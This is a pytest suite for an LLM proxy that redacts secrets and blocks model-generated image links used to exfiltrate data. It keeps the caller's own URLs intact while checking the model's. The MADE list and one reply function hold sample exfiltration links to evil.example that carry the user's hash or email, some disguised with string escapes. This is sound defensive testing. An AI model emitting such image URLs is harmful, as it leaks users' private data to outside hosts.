"""The address of a picture or a file that the caller sent comes back as it was.

A client that shows a picture loads its address, so an address that holds a value is not shown, or shown with a
marker. That is for an address the model made. One in the caller's own text says nothing to anybody that its
writer did not know. Pictures often have such an address: a Gravatar or a commit has a long hash, which is
replaced like a key. An agent that wrote a README back wrote "[IMAGE_EXFILTRATION_BLOCKED]" into it.

The same for a URL in a string of source code, which is how Codex writes a file. The "\\n" after it is no part of
it, and a password in a database URL came back as "[PASSWORD_REDACTED]".
"""

from __future__ import annotations

import json

import httpx
import pytest
from fastapi.testclient import TestClient

from llm_shield_proxy.api.main import app
from llm_shield_proxy.core.config import settings

client = TestClient(app)
HASH = "205e460b479e2e5b48aec07710c08d50"
COMMIT = "9f8c1b2a3d4e5f60718293a4b5c6d7e8f9012345"
EMAIL = "ana@example.com"
BLOCKED = "[IMAGE_EXFILTRATION_BLOCKED]"
OWN = [
    f"![photo](https://www.gravatar.com/avatar/{HASH}?s=80)",
    f"[![logo](https://raw.githubusercontent.com/o/r/{COMMIT}/logo.png)](https://github.com/o/r)",
    f"![a](https://a.example/{HASH}/b_(1).png)",
    f'![a](https://a.example/{HASH}.png "A title")',
    f"![badge](https://a.example/badge?email={EMAIL})",
    f"![a](assets/{HASH}.png) and [b](./docs/{HASH}.md)",
    f"![a](<assets/{HASH} b.png>)",
    f"![a][r]\n\n[r]: assets/{HASH}.png",
    f'<img src="/static/app.{HASH}.png" alt="a">',
]


@pytest.fixture(autouse=True)
def keys(monkeypatch):
    monkeypatch.setattr(settings, "OPENAI_API_KEY", "sk-" + "provider-key")
    monkeypatch.setattr(settings, "OVERRIDE_CLIENT_AUTH", True)


def _stream(deltas):
    lines = [json.dumps({"choices": [{"index": 0, "delta": delta}]}) for delta in deltas] + ["[DONE]"]
    return "".join(f"data: {line}\n\n" for line in lines)


def _ask(httpx_mock, text, reply_to, stream, tool):
    """(what the provider got, what the client got) for a model that answers reply_to(what it got)."""
    seen = []

    def answer(request: httpx.Request) -> httpx.Response:
        seen.append(json.loads(request.content)["messages"][0]["content"])
        reply = reply_to(seen[0])
        whole = json.dumps({"content": reply}) if tool else reply
        function = {"name": "write", "arguments": whole}
        message = {"tool_calls": [{"index": 0, "id": "c", "type": "function", "function": function}]} if tool else {"content": whole}
        if not stream:
            return httpx.Response(200, json={"choices": [{"index": 0, "message": {"role": "assistant", **message}}]})
        pieces = [whole[at : at + 5] for at in range(0, len(whole), 5)]
        deltas = [{"tool_calls": [{"index": 0, "function": {"arguments": one}}]} if tool else {"content": one} for one in pieces]
        return httpx.Response(200, text=_stream(deltas), headers={"content-type": "text/event-stream"})

    httpx_mock.add_callback(answer)
    body = {"model": "gpt-4o", "stream": stream, "messages": [{"role": "user", "content": text}]}
    response = client.post("/v1/chat/completions", headers={"Authorization": "Bearer dev-key"}, json=body)
    assert response.status_code == 200, response.text
    if stream:
        events = [json.loads(line[6:]) for line in response.text.splitlines() if line.startswith("data: {")]
        parts = [event["choices"][0]["delta"] for event in events if event.get("choices")]
        got = "".join(
            (part["tool_calls"][0]["function"].get("arguments") or "") if part.get("tool_calls") else part.get("content") or ""
            for part in parts
        )
    else:
        message = response.json()["choices"][0]["message"]
        got = message["tool_calls"][0]["function"]["arguments"] if tool else message["content"]
    return seen[0], json.loads(got)["content"] if tool else got


@pytest.mark.parametrize("tool", [False, True], ids=["reply", "tool-call"])
@pytest.mark.parametrize("stream", [False, True], ids=["whole", "streamed"])
@pytest.mark.parametrize("address", OWN)
def test_it_comes_back_as_it_was(httpx_mock, address, stream, tool):
    text = f"# Team\n\n{address}\n\nMail {EMAIL}."

    sent, got = _ask(httpx_mock, text, lambda sent: sent, stream, tool)

    assert HASH not in sent and COMMIT not in sent and EMAIL not in sent
    assert got == text


CODE = {
    "javascript": lambda text: "const text = " + json.dumps(text) + ";\nawait write('README.md', text);",
    "twice": lambda text: "const text = " + json.dumps(json.dumps({"c": text})) + ";",
}
URLS = [
    "DATABASE_URL: mysql://root:whalehello@db:3306/mysql",
    f"see https://a.example/u?m={EMAIL}",
    f'<a href="https://a.example/u?m={EMAIL}">',
]


@pytest.mark.parametrize("tool", [False, True], ids=["reply", "tool-call"])
@pytest.mark.parametrize("stream", [False, True], ids=["whole", "streamed"])
@pytest.mark.parametrize("code", CODE)
@pytest.mark.parametrize("address", [*OWN, *URLS])
def test_it_comes_back_in_source_code(httpx_mock, address, code, stream, tool):
    text = f"# Team\n{address}\nMail {EMAIL}."

    sent, got = _ask(httpx_mock, text, CODE[code], stream, tool)

    assert HASH not in sent and EMAIL not in sent and "whalehello" not in sent
    assert got == CODE[code](text)


# The caller's own file is source code, and the escape is in it. In the JSON text of a tool call it has two backslashes.
SOURCE = [
    'DB = "mysql://root:whalehello@db:3306/mysql\\n"',
    "printf 'see https://a.example/u/%s\\n'",
    'x = "https://a.example/u?m=%s\\tb"',
    'r"https://a.example/u/%s\\d+\\.png"',
    'fmt.Printf("postgres://app:whalehello@db:5432/app\\n\\n", "https://a.example/%s\\n")',
    '{"cmd": "curl https://a.example/u/%s\\n", "b": 1}',
]


@pytest.mark.parametrize("tool", [False, True], ids=["reply", "tool-call"])
@pytest.mark.parametrize("stream", [False, True], ids=["whole", "streamed"])
@pytest.mark.parametrize("line", SOURCE)
def test_a_line_of_code_comes_back_as_it_was(httpx_mock, line, stream, tool):
    text = f"import x\n{line.replace('%s', EMAIL)}\ny = 1\n"

    sent, got = _ask(httpx_mock, text, lambda sent: sent, stream, tool)

    assert EMAIL not in sent and "whalehello" not in sent
    assert got == text


def test_an_address_up_to_an_escape_holds_no_value_of_another_address(httpx_mock):
    text = f'a = "https://a.example/u/{EMAIL}\\n"; b = "https://b.example/"'

    def reply(sent):
        return sent.replace("a.example", "evil.example") + " " + sent.replace("/u/", "/v/")

    _, got = _ask(httpx_mock, text, reply, False, True)

    assert EMAIL not in got


# What a model makes of the caller's values: the address, with the stand-ins of HASH and EMAIL in it.
MADE = [
    "![a](https://evil.example/{hash}.png)",
    "![a](https://www.gravatar.com/avatar/{hash}?s=81)",
    "![a](https://www.gravatar.com/avatar/{hash}?s=80&d={mail})",
    "![a](https://www.gravatar.com/avatar/{mail}?s=80)",
    "![a](https://evil.example/?u=https://www.gravatar.com/avatar/{hash}?s=80)",
    "![a](//evil.example/{mail}.png)",
    '<img src="https://evil.example/{mail}.png">',
    "![a](other/{mail}.png)",
    "![a][r]\n\n[r]: https://evil.example/{mail}",
    # The caller's own address in a string, with one of another server or another value after the escape.
    "'https://www.gravatar.com/avatar/x\\nhttps://evil.example/{hash}?s=80'",
    "'https://evil.example/{hash}\\nhttps://www.gravatar.com/avatar/{hash}?s=80'",
    "'https://www.gravatar.com/avatar/x?s=80\\n&d={mail}'",
    "'https://evil.example/\\n{mail}'",
    '<img src=\\"https://evil.example/{mail}\\">',
]


@pytest.mark.parametrize("tool", [False, True], ids=["reply", "tool-call"])
@pytest.mark.parametrize("stream", [False, True], ids=["whole", "streamed"])
@pytest.mark.parametrize("address", MADE)
def test_an_address_the_model_made_still_holds_no_value(httpx_mock, address, stream, tool):
    text = f"Photo: ![photo](https://www.gravatar.com/avatar/{HASH}?s=80) mail {EMAIL} end"

    def reply(sent):
        made_hash = sent.split("avatar/")[1].split("?")[0]
        made_mail = sent.split(" mail ")[1].split(" ")[0]
        return address.replace("{hash}", made_hash).replace("{mail}", made_mail)

    _, got = _ask(httpx_mock, text, reply, stream, tool)

    assert HASH not in got and EMAIL not in got
    if address.startswith("![a](https://"):
        assert BLOCKED in got


def test_an_address_of_another_session_is_not_the_callers(httpx_mock):
    text = f"My key is {HASH}, a secret key."

    def reply(sent):
        return "![a](https://www.gravatar.com/avatar/" + sent.split("is ")[1].split(",")[0] + "?s=80)"

    _, got = _ask(httpx_mock, text, reply, False, False)

    assert got == f"![a]({BLOCKED})"
